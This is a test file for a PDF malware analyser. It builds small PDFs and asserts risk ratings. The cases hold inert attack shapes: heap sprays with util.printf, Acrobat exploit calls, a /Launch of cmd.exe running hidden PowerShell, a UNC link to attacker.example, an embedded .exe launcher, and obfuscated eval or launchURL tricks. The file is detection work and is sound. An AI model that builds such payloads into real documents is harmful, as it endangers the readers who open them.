'use strict';
// ════════════════════════════════════════════════════════════════════════════
// pdf-risk.test.js — a PDF is rated for what it does, not for what ordinary
// PDFs carry (src/renderers/pdf-renderer.js, the PDF_* rules in
// src/rules/document-threats.yar).
//
// Each case is a small PDF built here and analysed twice: by the Node
// build (dist/loupe-mcp.js: pdf.js, the renderer, YARA and the verdict, as
// an analyst sees it) and by the renderer with no pdf.js, as when pdf.js
// cannot open a damaged file. The malicious shapes are inert: nothing here
// runs.
// They cover the places a looser check loses them: names written with #xx
// escapes, scripts in Flate streams, actions packed in object streams and
// split over a /Next chain.
// ════════════════════════════════════════════════════════════════════════════

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const zlib = require('node:zlib');
const crypto = require('node:crypto');

const REPO = path.resolve(__dirname, '..', '..');
const BUNDLE = path.join(REPO, 'dist', 'loupe-mcp.js');

// A PDF from numbered objects. A value is a dictionary string, or
// { dict, stream } for a stream object (`stream` bytes, `flate` to
// compress them). `packed` lists object numbers written into one Flate
// object stream each ([[n, n…], …]); a file with packed objects gets a
// cross-reference stream, as current writers save.
// Encryption with an empty user password, as a reader opens it without a
// prompt: RC4 (R2), AES-128 (R4) or AES-256 (R6).
const PW_PAD = Buffer.from('28BF4E5E4E758A4164004E56FFFA01082E2E00B6D0683E802F0CA9FE6453697A', 'hex');
const md5 = (...b) => { const h = crypto.createHash('md5'); for (const x of b) h.update(x); return h.digest(); };
function rc4(key, data) {
  const S = Array.from({ length: 256 }, (_, i) => i);
  for (let i = 0, j = 0; i < 256; i++) { j = (j + S[i] + key[i % key.length]) & 255; [S[i], S[j]] = [S[j], S[i]]; }
  const out = Buffer.alloc(data.length);
  for (let k = 0, i = 0, j = 0; k < data.length; k++) { i = (i + 1) & 255; j = (j + S[i]) & 255; [S[i], S[j]] = [S[j], S[i]]; out[k] = data[k] ^ S[(S[i] + S[j]) & 255]; }
  return out;
}
function hash2B(salt) {
  let K = crypto.createHash('sha256').update(salt).digest();
  let E = Buffer.from([0]);
  for (let i = 0; i < 64 || E[E.length - 1] > i - 32; i++) {
    const c = crypto.createCipheriv('aes-128-cbc', K.subarray(0, 16), K.subarray(16, 32));
    c.setAutoPadding(false);
    E = Buffer.concat([c.update(Buffer.concat(Array(64).fill(K))), c.final()]);
    let sum = 0;
    for (let j = 0; j < 16; j++) sum += E[j];
    K = crypto.createHash(['sha256', 'sha384', 'sha512'][sum % 3]).update(E).digest();
  }
  return K.subarray(0, 32);
}
function encryption(kind) {
  const id = Buffer.from('0123456789abcdef0123456789abcdef', 'hex');
  const P = -1028;
  const Pb = Buffer.alloc(4); Pb.writeInt32LE(P);
  if (kind === 'aes256') {
    const key = crypto.randomBytes(32), vs = crypto.randomBytes(8), ks = crypto.randomBytes(8);
    const c = crypto.createCipheriv('aes-256-cbc', hash2B(ks), Buffer.alloc(16));
    c.setAutoPadding(false);
    const UE = Buffer.concat([c.update(key), c.final()]);
    return { id, key, aes: 256, dict: `/Filter /Standard /V 5 /R 6 /Length 256 /CF << /StdCF << /CFM /AESV3 /Length 32 >> >> /StmF /StdCF /StrF /StdCF /O <${crypto.randomBytes(48).toString('hex')}> /U <${Buffer.concat([hash2B(vs), vs, ks]).toString('hex')}> /OE <${crypto.randomBytes(32).toString('hex')}> /UE <${UE.toString('hex')}> /P ${P}` };
  }
  if (kind === 'aes128') {
    let ok = md5(PW_PAD);
    for (let i = 0; i < 50; i++) ok = md5(ok);
    let O = rc4(ok, PW_PAD);
    for (let i = 1; i <= 19; i++) O = rc4(ok.map(b => b ^ i), O);
    let key = md5(PW_PAD, O, Pb, id);
    for (let i = 0; i < 50; i++) key = md5(key);
    let U = rc4(key, md5(PW_PAD, id));
    for (let i = 1; i <= 19; i++) U = rc4(key.map(b => b ^ i), U);
    return { id, key, aes: 128, dict: `/Filter /Standard /V 4 /R 4 /Length 128 /CF << /StdCF << /CFM /AESV2 /Length 16 >> >> /StmF /StdCF /StrF /StdCF /O <${O.toString('hex')}> /U <${Buffer.concat([U, Buffer.alloc(16)]).toString('hex')}> /P ${P}` };
  }
  const O = rc4(md5(PW_PAD).subarray(0, 5), PW_PAD);
  const key = md5(PW_PAD, O, Pb, id).subarray(0, 5);
  return { id, key, aes: 0, dict: `/Filter /Standard /V 1 /R 2 /O <${O.toString('hex')}> /U <${rc4(key, PW_PAD).toString('hex')}> /P ${P}` };
}
function encryptObject(enc, n, data) {
  if (enc.aes === 256) { const iv = crypto.randomBytes(16); const c = crypto.createCipheriv('aes-256-cbc', enc.key, iv); return Buffer.concat([iv, c.update(data), c.final()]); }
  const b = Buffer.alloc(5); b.writeUIntLE(n, 0, 3);
  const k = md5(enc.key, b, enc.aes ? Buffer.from('sAlT') : Buffer.alloc(0)).subarray(0, Math.min(16, enc.key.length + 5));
  if (!enc.aes) return rc4(k, data);
  const iv = crypto.randomBytes(16);
  const c = crypto.createCipheriv('aes-128-cbc', k, iv);
  return Buffer.concat([iv, c.update(data), c.final()]);
}
// Literal strings of an object's dictionary, encrypted (as hex strings).
const encryptStrings = (enc, n, text) => text.replace(/\((?:\\[\s\S]|[^\\()])*\)/g, (lit) =>
  '<' + encryptObject(enc, n, Buffer.from(lit.slice(1, -1).replace(/\\([()\\])/g, '$1'), 'latin1')).toString('hex') + '>');

function buildPdf(objects, { packed = [], version = '1.7', trailer = '', encrypt = '' } = {}) {
  const out = [Buffer.from(`%PDF-${version}\n%\xe2\xe3\xcf\xd3\n`, 'latin1')];
  let size = out[0].length;
  const push = (b) => { out.push(b); size += b.length; };
  const nums = Object.keys(objects).map(Number);
  const inStm = new Map();
  let next = Math.max(...nums) + 1;
  const enc = encrypt ? encryption(encrypt) : null;
  const encNum = enc ? next++ : 0;
  if (enc) trailer += `/Encrypt ${encNum} 0 R /ID [<${enc.id.toString('hex')}> <${enc.id.toString('hex')}>] `;
  const stms = packed.map(list => {
    const n = next++;
    list.forEach((m, i) => inStm.set(m, { stm: n, i }));
    return { n, list };
  });
  const offsets = new Map();
  const streamObj = (n, dict, data) => {
    offsets.set(n, size);
    push(Buffer.from(`${n} 0 obj\n${dict.replace(/>>\s*$/, '')} /Length ${data.length} >>\nstream\n`, 'latin1'));
    push(data);
    push(Buffer.from('\nendstream\nendobj\n', 'latin1'));
  };
  for (const n of nums) {
    if (inStm.has(n)) continue;
    const v = objects[n];
    if (typeof v === 'string') {
      offsets.set(n, size);
      push(Buffer.from(`${n} 0 obj\n${enc ? encryptStrings(enc, n, v) : v}\nendobj\n`, 'latin1'));
    } else {
      let data = Buffer.isBuffer(v.stream) ? v.stream : Buffer.from(v.stream, 'latin1');
      let dict = v.dict || '<< >>';
      if (v.flate) { data = zlib.deflateSync(data); dict = dict.replace(/>>\s*$/, '') + ' /Filter /FlateDecode >>'; }
      streamObj(n, dict, enc ? encryptObject(enc, n, data) : data);
    }
  }
  if (enc) {
    offsets.set(encNum, size);
    push(Buffer.from(`${encNum} 0 obj\n<< ${enc.dict} >>\nendobj\n`, 'latin1'));
  }
  for (const { n, list } of stms) {
    let header = '', body = '';
    for (const m of list) { header += `${m} ${body.length} `; body += objects[m] + '\n'; }
    const data = zlib.deflateSync(Buffer.from(header + body, 'latin1'));
    streamObj(n, `<< /Type /ObjStm /N ${list.length} /First ${header.length} /Filter /FlateDecode >>`,
      enc ? encryptObject(enc, n, data) : data);
  }
  const max = next;
  if (!stms.length) {
    const xref = size;
    let t = `xref\n0 ${max}\n0000000000 65535 f \n`;
    for (let n = 1; n < max; n++) {
      t += offsets.has(n) ? `${String(offsets.get(n)).padStart(10, '0')} 00000 n \n` : '0000000000 65535 f \n';
    }
    push(Buffer.from(`${t}trailer\n<< /Size ${max} /Root 1 0 R ${trailer}>>\nstartxref\n${xref}\n%%EOF\n`, 'latin1'));
    return Buffer.concat(out);
  }
  const xrefNum = next;
  const xrefAt = size;
  const rows = [];
  const row = (type, a, b) => { const r = Buffer.alloc(7); r[0] = type; r.writeUInt32BE(a, 1); r.writeUInt16BE(b, 5); rows.push(r); };
  row(0, 0, 0xFFFF);
  for (let n = 1; n < xrefNum; n++) {
    if (inStm.has(n)) row(2, inStm.get(n).stm, inStm.get(n).i);
    else if (offsets.has(n)) row(1, offsets.get(n), 0);
    else row(0, 0, 0);
  }
  row(1, xrefAt, 0);
  const data = zlib.deflateSync(Buffer.concat(rows));
  push(Buffer.from(`${xrefNum} 0 obj\n<< /Type /XRef /Size ${xrefNum + 1} /W [1 4 2] /Root 1 0 R ${trailer}/Filter /FlateDecode /Length ${data.length} >>\nstream\n`, 'latin1'));
  push(data);
  push(Buffer.from(`\nendstream\nendobj\nstartxref\n${xrefAt}\n%%EOF\n`, 'latin1'));
  return Buffer.concat(out);
}

const PAGES = {
  2: '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
  3: '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 120] >>',
};
const pdf = (objects, opts) => buildPdf(Object.assign({}, PAGES, objects), opts);
const catalog = (extra) => `<< /Type /Catalog /Pages 2 0 R ${extra || ''} >>`;
// A page with one link or form-field annotation (object 9) doing `action`.
const withAnnot = (sub, action) => ({
  3: '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 120] /Annots [9 0 R] >>',
  9: `<< /Type /Annot /Subtype /${sub} /Rect [0 0 100 20] ${sub === 'Widget' ? '/FT /Btn /T (b1) ' : ''}/A ${action} >>`,
});

let L, an, tmp, roots;
test.before(() => {
  assert.ok(fs.existsSync(BUNDLE), 'dist/loupe-mcp.js is missing: python3 scripts/build.py --node');
  L = require(BUNDLE);
  tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'loupe-pdf-'));
  roots = L.LoupeFiles.makeRoots([tmp]);
  an = L.LoupeAnalyser.create({ timeoutMs: 60000, memoryMb: 512 });
});
test.after(async () => {
  if (an) await an.close();
  if (tmp) fs.rmSync(tmp, { recursive: true, force: true });
});

let seq = 0;
async function analyse(bytes) {
  const file = path.join(tmp, `case-${++seq}.pdf`);
  fs.writeFileSync(file, bytes);
  const { entry } = await an.open(L.LoupeFiles.locate(roots, file), { roots });
  const root = entry.report.root;
  const drivers = ((root.verdict && root.verdict.drivers) || []).map(d => `${d.severity} ${d.label} ${d.detail || ''}`);
  const rows = (root.detections || []).map(d => `${d.severity} ${d.rule || ''} ${d.text || ''}`);
  return { tier: root.severity, drivers, rows, root };
}
// The renderer alone, without pdf.js: what is left when pdf.js cannot
// open a damaged file. It reads the object graph itself.
let Raw;
async function analyseRaw(bytes) {
  if (!Raw) {
    const { loadModules } = require('../helpers/load-bundle.js');
    Raw = loadModules(['src/constants.js', 'src/util/bytes.js', 'src/util/cipher.js', 'src/hashes.js', 'src/decompressor.js', 'src/container-yara.js',
      'src/inner-files.js', 'src/renderers/pdf-renderer.js'],
    { expose: ['PdfRenderer'], shims: { DecompressionStream, Blob, Response, crypto: globalThis.crypto, atob } });
  }
  const u8 = new Uint8Array(bytes);
  const f = await new Raw.PdfRenderer().analyzeForSecurity(u8.buffer, 'case.pdf');
  const drivers = f.externalRefs.filter(x => x.severity !== 'info').map(x => `${x.severity} ${x.url || x.value} ${x.note || ''}`);
  // A medium "Analysis incomplete" entry lifts the tier in the verdict
  // (verdict.js), not in the renderer's own `risk`.
  const lost = (f.incomplete || []).some(x => x.severity === 'medium');
  const tier = lost && !(RANK[f.risk] >= RANK.medium) ? 'medium' : f.risk;
  return { tier, drivers, rows: [], raw: true };
}

// Each case runs twice: through the Node build (pdf.js, YARA and the
// verdict), and through the renderer without pdf.js.
function def(name, fn) {
  test(name, () => fn(analyse));
  test(`${name} — without pdf.js`, () => fn(analyseRaw));
}

const RANK = { low: 0, medium: 1, high: 2, critical: 3 };
function atLeast(r, tier, re) {
  assert.ok(RANK[r.tier] >= RANK[tier], `expected ≥ ${tier}, got ${r.tier}: ${r.drivers.join(' | ')}`);
  if (re) assert.ok(r.drivers.some(d => re.test(d)), `no driver matches ${re}: ${r.drivers.join(' | ')}`);
}
function exactly(r, tier) {
  assert.equal(r.tier, tier, `expected ${tier}: ${r.drivers.join(' | ')}`);
}

// ── What must still rate ────────────────────────────────────────────────────

def('auto-run JavaScript that evaluates decoded text is high', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/OpenAction 5 0 R'),
    5: '<< /Type /Action /S /JavaScript /JS (var p = "%61%6c%65%72%74%28%31%29"; eval\\(unescape\\(p\\)\\);) >>',
  }));
  atLeast(r, 'high', /evaluates decoded text|eval/);
});

def('a heap spray with util.printf is critical, from a document-level script', async (analyse) => {
  const js = 'var sc = unescape("%u9090%u9090%u0c0c%u0c0c%u4141%u4141"); var b = sc;' +
    ' while (b.length < 0x40000) b += b; var a = []; for (var i = 0; i < 200; i++) a[i] = b + sc;' +
    ' util.printf("%45000f", 1.2e306);';
  const r = await analyse(pdf({
    1: catalog('/Names << /JavaScript 6 0 R >>'),
    6: '<< /Names [(x) 7 0 R] >>',
    7: '<< /S /JavaScript /JS 8 0 R >>',
    8: { stream: js, flate: true },
  }));
  atLeast(r, 'critical', /util\.printf/);
});

for (const [call, re] of [
  ['util.printf("%45000f", 1);', /util\.printf/],
  ['Collab.getIcon("N." + "x");', /Collab\.getIcon/],
  ['Collab.collectEmailInfo({ subj: "x", msg: "y" });', /collectEmailInfo/],
  ['media.newPlayer(null);', /media\.newPlayer/],
  ['this.getAnnots({ nPage: -1 });', /getAnnots/],
]) {
  def(`an Acrobat exploit call is high even on a click: ${call.split('(')[0]}`, async (analyse) => {
    const r = await analyse(pdf(Object.assign({ 1: catalog('/AcroForm << /Fields [9 0 R] >>') },
      withAnnot('Widget', `<< /S /JavaScript /JS (${call.replace(/[\\()]/g, '\\$&')}) >>`))));
    atLeast(r, 'high', re);
  });
}

def('/Launch of cmd.exe with parameters is critical', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/OpenAction 5 0 R'),
    5: '<< /S /Launch /Win << /F (cmd.exe) /P (/c powershell -nop -w hidden -c iex) >> >>',
  }));
  atLeast(r, 'critical');
  if (!r.raw) assert.ok(r.rows.some(x => /critical PDF_Launch_Program/.test(x)), r.rows.join(' | '));
  assert.ok(r.drivers.some(d => /cmd\.exe/.test(d)), r.drivers.join(' | '));
});

def('/Launch of an executable behind a file specification is critical', async (analyse) => {
  const r = await analyse(pdf(Object.assign({ 1: catalog(), 10: '<< /Type /Filespec /F (invoice.exe) >>' },
    withAnnot('Link', '<< /S /Launch /F 10 0 R >>'))));
  atLeast(r, 'critical', /invoice\.exe/);
});

def('/OpenAction to a /URI is high', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/OpenAction << /S /URI /URI (https://login.example.net/verify) >>'),
  }));
  atLeast(r, 'high', /^high https:\/\/login\.example\.net\/verify /);
});

def('/GoToR to a UNC path is high', async (analyse) => {
  const r = await analyse(pdf(Object.assign({ 1: catalog() },
    withAnnot('Link', '<< /S /GoToR /F (\\\\\\\\attacker.example\\\\share\\\\doc.pdf) /D [0 /Fit] >>'))));
  atLeast(r, 'high', /\\\\attacker\.example\\share\\doc\.pdf/);
});

def('exportDataObject launching an attached .exe is critical', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/Names << /EmbeddedFiles 10 0 R >> /OpenAction 5 0 R'),
    5: '<< /S /JavaScript /JS (this.exportDataObject\\({ cName: "update.exe", nLaunch: 2 }\\);) >>',
    10: '<< /Names [(update.exe) 11 0 R] >>',
    11: '<< /Type /Filespec /F (update.exe) /EF << /F 12 0 R >> >>',
    12: { dict: '<< /Type /EmbeddedFile >>', stream: 'MZ\x90\x00 inert test bytes' },
  }));
  atLeast(r, 'critical', /exportDataObject|update\.exe/);
});

def('#xx-escaped names and a Flate-compressed script are read', async (analyse) => {
  // /O#70enAction, /J#61vaScript, /J#53: an escaped name is the same name.
  const r = await analyse(pdf({
    1: '<< /Type /Catalog /Pages 2 0 R /O#70enAction 5 0 R >>',
    5: '<< /Type /Action /S /J#61vaScript /J#53 6 0 R >>',
    6: { stream: 'var x = unescape("%u4141%u4141%u4141%u4141"); eval(unescape(x));', flate: true },
  }));
  atLeast(r, 'high', /runs when the document opens/);
});

def('a script behind an ASCIIHex + Flate filter chain is read', async (analyse) => {
  const js = Buffer.from('Collab.getIcon("x");');
  const hex = zlib.deflateSync(js).toString('hex') + '>';
  const r = await analyse(pdf({
    1: catalog('/OpenAction 5 0 R'),
    5: '<< /S /JavaScript /JS 6 0 R >>',
    6: { dict: '<< /Filter [/ASCIIHexDecode /FlateDecode] >>', stream: hex },
  }));
  atLeast(r, 'high', /Collab\.getIcon/);
});

def('a script split over a /Next chain in two object streams is read as a whole', async (analyse) => {
  // The catalog and the first action in one object stream, the next in
  // another; the spray and the exploit call are in different scripts.
  const r = await analyse(pdf({
    1: catalog('/OpenAction 5 0 R'),
    5: '<< /S /JavaScript /JS (var s = unescape\\("%u0c0c%u0c0c%u0c0c%u0c0c"\\);) /Next 6 0 R >>',
    6: '<< /S /JavaScript /JS 7 0 R >>',
    7: { stream: 'media.newPlayer(null);', flate: true },
  }, { packed: [[1, 5], [6]], version: '1.5' }));
  atLeast(r, 'critical', /media\.newPlayer/);
});

def('auto-run script that cannot be read is medium and says so', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/OpenAction 5 0 R'),
    5: '<< /S /JavaScript /JS 6 0 R >>',
    // Flate-labelled bytes that do not inflate: neither pdf.js nor Loupe
    // can read the script.
    6: { dict: '<< /Filter /FlateDecode >>', stream: '\x78\x9c\xff\xfe\x00\x13\x37\xde\xad\xbe\xef' },
  }));
  exactly(r, 'medium');
  assert.ok(r.drivers.some(d => /could not be read/.test(d)), r.drivers.join(' | '));
});

def('auto-run script that opens a URL is high', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/OpenAction 5 0 R'),
    5: '<< /S /JavaScript /JS (app.alert\\("Loading document..."\\); app.launchURL\\("https://cdn.example.org/doc.php", true\\);) >>',
  }));
  atLeast(r, 'high', /launchURL/);
});

// ── What ordinary PDFs carry ────────────────────────────────────────────────

def('form scripts, a view open action and links are low', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/OpenAction [3 0 R /Fit] /AcroForm << /Fields [9 0 R] >>'),
    3: '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 120] /Annots [9 0 R 10 0 R] >>',
    9: '<< /Type /Annot /Subtype /Widget /FT /Tx /T (amount) /Rect [0 0 100 20] /AA << /F << /S /JavaScript /JS (AFNumber_Format\\(2, 0, 0, 0, "", true\\);) >> /K << /S /JavaScript /JS (AFNumber_Keystroke\\(2, 0, 0, 0, "", true\\);) >> >> >>',
    10: '<< /Type /Annot /Subtype /Link /Rect [0 30 100 50] /A << /S /URI /URI (https://www.example.org/help) >> >>',
  }));
  exactly(r, 'low');
});

def("Adobe's Reader version check is low", async (analyse) => {
  const vars = 'if (typeof(ADBE.Reader_Value_Asked) == "undefined") ADBE.Reader_Value_Asked = false; ' +
    'ADBE.Reader_Value_New_Version_URL = "http://cgi.adobe.com/special/acrobat/update"; ' +
    'ADBE.Viewer_Value_New_Version_URL = "http://cgi.adobe.com/special/acrobat/update";';
  const check = 'if (app.viewerVersion < 9.0) { if (app.alert(ADBE.Reader_string_Need_New_Version_Msg, 1, 1) == 1) ' +
    'this.getURL(ADBE.Reader_Value_New_Version_URL + ADBE.SYSINFO, false); } ' +
    'else app.launchURL(ADBE.Viewer_Value_New_Version_URL + ADBE.SYSINFO, true);';
  const r = await analyse(pdf({
    1: catalog('/Names << /JavaScript 6 0 R >>'),
    6: '<< /Names [(!ADBE::0100_VersChkVars) 7 0 R (!ADBE::0200_VersChkCode) 8 0 R] >>',
    7: '<< /S /JavaScript /JS 11 0 R >>',
    8: '<< /S /JavaScript /JS 12 0 R >>',
    11: { stream: vars, flate: true },
    12: { stream: check, flate: true },
  }));
  exactly(r, 'low');
});

def('the same check pointing somewhere else is rated', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/Names << /JavaScript 6 0 R >>'),
    6: '<< /Names [(!ADBE::0200_VersChkCode) 7 0 R] >>',
    7: '<< /S /JavaScript /JS (ADBE.Reader_Value_New_Version_URL = "https://reader-update.example.net/get"; this.getURL\\(ADBE.Reader_Value_New_Version_URL, false\\);) >>',
  }));
  atLeast(r, 'high', /getURL/);
});

def('print on open, a sibling GoToR, a GoToE into an attachment and JBIG2 are low', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/OpenAction 5 0 R /Names << /EmbeddedFiles 12 0 R >>'),
    3: '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 120] /Annots [9 0 R 10 0 R] /Resources << /XObject << /Im 11 0 R >> >> >>',
    5: '<< /S /JavaScript /JS (this.print\\({bUI: true, bSilent: false}\\);) >>',
    9: '<< /Type /Annot /Subtype /Link /Rect [0 0 100 20] /A << /S /GoToR /F (chapter2.pdf) /D [0 /Fit] >> >>',
    10: '<< /Type /Annot /Subtype /Link /Rect [0 30 100 50] /A << /S /GoToE /T << /R /C /N (annex.pdf) >> /D [0 /Fit] >> >>',
    11: { dict: '<< /Type /XObject /Subtype /Image /Width 8 /Height 8 /BitsPerComponent 1 /Filter /JBIG2Decode >>', stream: '\x00\x00' },
    12: '<< /Names [(annex.pdf) 13 0 R] >>',
    13: '<< /Type /Filespec /F (annex.pdf) /EF << /F 14 0 R >> >>',
    14: { dict: '<< /Type /EmbeddedFile /Subtype /application#2Fpdf >>', stream: '%PDF-1.4\n%%EOF\n' },
  }));
  exactly(r, 'low');
});

def('/Launch of a document is medium, not critical', async (analyse) => {
  const r = await analyse(pdf(Object.assign({ 1: catalog() },
    withAnnot('Link', '<< /S /Launch /F (appendix.pdf) >>'))));
  exactly(r, 'medium');
});

// ── Scripts written around the tables ───────────────────────────────────────
// A script that runs on open is read back as code (comments dropped,
// escapes decoded, x["name"] as x.name, literal strings joined) and rated
// by what it does; one that is not recognisably form code is medium at
// least. A payload kept elsewhere in the document (its info dictionary, a
// field, the page text) and evaluated on open is high.
const PAYLOAD = 'app.launchURL("https://cdn.example.org/doc.php", true);';
const onOpen = (js, extra) => pdf(Object.assign({
  1: catalog('/OpenAction 5 0 R'),
  5: `<< /S /JavaScript /JS (${js.replace(/[\\()]/g, '\\$&')}) >>`,
}, extra || {}), extra && extra[20] ? { trailer: '/Info 20 0 R ' } : undefined);
const withInfo = { 20: `<< /Title (${PAYLOAD.replace(/[\\()]/g, '\\$&')}) >>` };

for (const [name, js, extra] of [
  ['eval by another name', 'var e = eval; e(this.info.Title);', withInfo],
  ['a member picked by String.fromCharCode', 'this[String.fromCharCode(101, 118, 97, 108)](this.info.Title);', withInfo],
  ['app.setTimeOut of document text', 'app.setTimeOut(this.info.Title, 1);', withInfo],
  ['the Function constructor', '[].constructor.constructor(this.info.Title)();', withInfo],
  ['an escaped identifier', '\\u0065val(this.info.Title);', withInfo],
  ['a comment inside the call', 'eval/**/(this.info.Title);', withInfo],
  ['eval of a field value', 'eval(this.getField("a").value);'],
  ['eval of the page text', 'var s = ""; for (var i = 0; i < this.getPageNumWords(0); i++) s += this.getPageNthWord(0, i); eval(s);'],
  ['eval of an attachment', 'eval(util.stringFromStream(this.getDataObjectContents("a")));'],
  ['app["launchURL"]', 'app["launchURL"]("https://cdn.example.org/doc.php", true);'],
  ['a variable holding app', 'var a = app; a.launchURL("https://cdn.example.org/doc.php", true);'],
  ['with (app)', 'with (app) { launchURL("https://cdn.example.org/doc.php", true); }'],
  ['a member name in a variable', 'var f = "launchURL"; app[f]("https://cdn.example.org/doc.php");'],
  ['an escape inside the member name', 'app.l\\u0061unchURL("https://cdn.example.org/doc.php", true);'],
  ['a heap spray in a for loop', 'var s = unescape("%u0c0c" + "%u0c0c"); for (; s.length < 0x100000;) s += s;'],
]) {
  def(`auto-run script hidden with ${name} is high`, async (analyse) => {
    atLeast(await analyse(onOpen(js, extra)), 'high', /runs when the document opens/);
  });
}

def('auto-run script padded past 4 MB is still read', async (analyse) => {
  atLeast(await analyse(onOpen('/*' + 'A'.repeat(5 * 1024 * 1024) + '*/ var e = eval; e(this.info.Title);', withInfo)), 'high', /eval used by another name/);
});

def('auto-run script that calls what form code does not is medium and says so', async (analyse) => {
  const r = await analyse(onOpen('var f = this.getField("b1"); f.setAction("Calculate", "x"); this.removeField("b1");'));
  exactly(r, 'medium');
  assert.ok(r.drivers.some(d => /not recognisably form code: calls setAction, removeField/.test(d)), r.drivers.join(' | '));
});

def('a script that runs when the document closes is rated like one on open', async (analyse) => {
  const r = await analyse(pdf({ 1: catalog(`/AA << /WC << /S /JavaScript /JS (${PAYLOAD.replace(/[\\()]/g, '\\$&')}) >> >>`) }));
  atLeast(r, 'high', /launchURL/);
});

def('eval by another name on a click is medium', async (analyse) => {
  const r = await analyse(pdf(Object.assign({ 1: catalog('/AcroForm << /Fields [9 0 R] >>') },
    withAnnot('Widget', '<< /S /JavaScript /JS (var e = eval; e\\(this.info.Title\\);) >>'))));
  exactly(r, 'medium');
});

def('ordinary on-open form code is low', async (analyse) => {
  const lib = 'function total() { var s = 0; for (var i = 1; i <= 3; i++) s += Number(this.getField("q" + i).value); return s; } ' +
    'this.getField("sum").value = util.printf("%,0.2f", total()); this.getField("date").value = util.printd("dd.mm.yyyy", new Date()); ' +
    'app.setTimeOut("this.getField(\'name\').setFocus();", 200); if (app.viewerVersion < 8) app.alert("Please update your reader.");';
  const r = await analyse(pdf({
    1: catalog('/Names << /JavaScript 6 0 R >>'),
    6: '<< /Names [(lib) 7 0 R] >>',
    7: '<< /S /JavaScript /JS 8 0 R >>',
    8: { stream: lib, flate: true },
  }));
  exactly(r, 'low');
});

// ── XFA: scripts by the event that runs them ────────────────────────────────
const xfaPdf = (event, body, extra) => {
  const xdp = '<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/"><template xmlns="http://www.xfa.org/schema/xfa-template/2.5/">' +
    `<subform name="form1">${extra || ''}<field name="total"><event activity="${event}">${body}</event></field></subform></template></xdp:xdp>`;
  return pdf({ 1: catalog('/AcroForm 6 0 R'), 6: '<< /Fields [] /XFA 7 0 R >>', 7: { stream: xdp, flate: true } });
};
const xfaJs = (js) => `<script contentType="application/x-javascript">${js}</script>`;

def('XFA initialize script that opens a URL is high', async (analyse) => {
  atLeast(await analyse(xfaPdf('initialize', xfaJs('xfa.host.gotoURL("https://cdn.example.org/doc.php");'))), 'high', /XFA script that runs when the form opens/);
});
def('XFA docReady script with eval by another name is high', async (analyse) => {
  atLeast(await analyse(xfaPdf('docReady', xfaJs('var e = eval; e(xfa.resolveNode("form1.total").rawValue);'))), 'high', /eval used by another name/);
});
def('XFA form that submits itself on initialize is high', async (analyse) => {
  atLeast(await analyse(xfaPdf('initialize', '<submit format="xdp" target="https://cdn.example.org/collect"/>')), 'high', /submits itself when it opens/);
});
def('XFA FormCalc that fetches a URL on load is high', async (analyse) => {
  atLeast(await analyse(xfaPdf('initialize', '<script>$.rawValue = Get("https://cdn.example.org/p")</script>')), 'high', /FormCalc/);
});
def('XFA form code on load and a click that opens a URL are low', async (analyse) => {
  const lib = '<variables><script name="util2" contentType="application/x-javascript">function sum(a) { return a.rawValue + 1; }</script></variables>';
  const r = await analyse(xfaPdf('click', xfaJs('xfa.host.gotoURL("https://www.example.org/help");'),
    lib + '<field name="a"><event activity="initialize">' + xfaJs('this.rawValue = util2.sum(xfa.resolveNode("form1.total")); var d = this.getDeltas(); xfa.host.messageBox("Ready");') + '</event></field>'));
  exactly(r, 'low');
});

// ── What the reader must still see ──────────────────────────────────────────
def('/S given indirectly and a /JavaScript#00 name are read', async (analyse) => {
  atLeast(await analyse(pdf({
    1: catalog('/OpenAction 5 0 R /AA << /WC 7 0 R >>'),
    5: `<< /S 6 0 R /JS (${PAYLOAD.replace(/[\\()]/g, '\\$&')}) >>`,
    6: '/JavaScript',
    7: `<< /S /JavaScript#00 /JS (${PAYLOAD.replace(/[\\()]/g, '\\$&')}) >>`,
  })), 'high', /launchURL/);
});

def("a Rendition action's script on a Screen annotation's page-visible event is read", async (analyse) => {
  atLeast(await analyse(pdf({
    1: catalog(),
    3: '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 120] /Annots [9 0 R] >>',
    9: `<< /Type /Annot /Subtype /Screen /Rect [0 0 10 10] /AA << /PV << /S /Rendition /OP 4 /JS (${PAYLOAD.replace(/[\\()]/g, '\\$&')}) >> >> >>`,
  })), 'high', /launchURL/);
});

// LZW (PDF's, EarlyChange 1) and RunLength, for the filters below.
function lzw(buf) {
  const out = [];
  let bits = 0, nb = 0, width = 9;
  const emit = (c) => { bits = (bits << width) | c; nb += width; while (nb >= 8) { out.push((bits >>> (nb - 8)) & 255); nb -= 8; } bits &= (1 << nb) - 1; };
  emit(256);
  const dict = new Map();
  for (let i = 0; i < 256; i++) dict.set(String.fromCharCode(i), i);
  let next = 258, w = '';
  for (const ch of buf.toString('latin1')) {
    const wc = w + ch;
    if (dict.has(wc)) { w = wc; continue; }
    emit(dict.get(w));
    dict.set(wc, next++);
    if (next + 1 > (1 << width) && width < 12) width++;
    w = ch;
  }
  if (w) emit(dict.get(w));
  emit(257);
  if (nb) out.push((bits << (8 - nb)) & 255);
  return Buffer.from(out);
}
const runLength = (buf) => Buffer.concat([...Array(Math.ceil(buf.length / 128)).keys()].map(i => {
  const c = buf.subarray(i * 128, i * 128 + 128);
  return Buffer.concat([Buffer.from([c.length - 1]), c]);
}).concat([Buffer.from([128])]));

for (const [name, dict, data] of [
  ['LZW', '<< /Filter /LZWDecode >>', lzw(Buffer.from(PAYLOAD))],
  ['RunLength', '<< /Filter /RunLengthDecode >>', runLength(Buffer.from(PAYLOAD))],
  ['Flate with a PNG predictor', '<< /Filter /FlateDecode /DecodeParms << /Predictor 12 /Columns 8 >> >>',
